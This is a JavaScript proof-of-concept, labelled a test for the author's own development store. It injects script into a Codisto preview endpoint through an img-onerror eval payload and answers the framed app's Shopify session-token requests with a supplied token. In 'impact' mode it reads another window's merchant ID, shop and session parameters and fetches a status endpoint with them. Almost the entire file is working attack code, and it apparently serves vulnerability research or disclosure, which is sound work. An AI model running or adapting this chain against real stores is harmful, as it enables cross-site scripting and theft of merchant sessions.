/* Test script for our own development store. Holds no secrets. */
var d0=document.getElementById('zq1498');d0.innerHTML='<p>Security test page of our own development store.</p><button id="zqgo">Open</button><pre id="zqlog" style="white-space:pre-wrap"></pre>';
(function(){
  /* #m=alert|impact|control & s=own app session & t=own app token & v=store handle of the other window */
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'alert', L=document.getElementById('zqlog'), B=document.getElementById('zqgo');
  function log(x){L.textContent+=x+'\n';}
  if(m==='start'){ B.onclick=function(){ p.set('m','impact'); window.open(location.pathname+'#'+p.toString(),'zqattack'); location.href='https://admin.shopify.com/store/'+p.get('v')+'/apps/shopify-marketplace-connect/home'; }; return; }
  B.remove();
  var O='https://shopui.codisto.com', code='alert(document.domain)';
  if(m==='impact') code='('+function(){
    var n=0,i=setInterval(function(){ n++; var o=parent.opener,k,w;
      try{ for(k=0;k<o.length;k++){ try{ w=o[k]; if(w.Codisto&&w.Codisto.MerchantID&&/session=/.test(w.location.search)){ clearInterval(i);
        var q=new URLSearchParams(w.location.search);
        parent.postMessage({zq:'read from the other window on '+document.domain,url:w.location.origin+w.location.pathname,merchant:w.Codisto.MerchantID,shop:q.get('shop'),session:q.get('session')},'*');
        fetch('/'+w.Codisto.MerchantID+'/status?session='+q.get('session')+'&shop='+q.get('shop')).then(function(r){return r.text();}).then(function(t){parent.postMessage({zq:'GET status',body:t.slice(0,600)},'*');});
        return; } }catch(e){} } }catch(e){ }
      if(n>60){clearInterval(i);parent.postMessage({zq:'nothing found',frames:o&&o.length},'*');} },500);
  }+')()';
  var html=m==='control'?'<div id=content><b>control, no script</b></div>':'<div id=content><img src=x onerror="eval(decodeURIComponent(location.hash.slice(1)))"></div>';
  var u=O+'/1251839/etsydescriptionpreview?content='+encodeURIComponent(html)+'&embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  var f=document.createElement('iframe'), sent=0; f.style.cssText='width:100%;height:420px'; f.src=u;
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(JSON.stringify(d,null,1)); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST'){ log('token request answered '+(++sent));
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O);
      if(sent===1) setTimeout(function(){ log('fragment added'); f.src=u+'#'+encodeURIComponent(code); },5000); } });
  d0.insertBefore(f,d0.firstChild);
})();
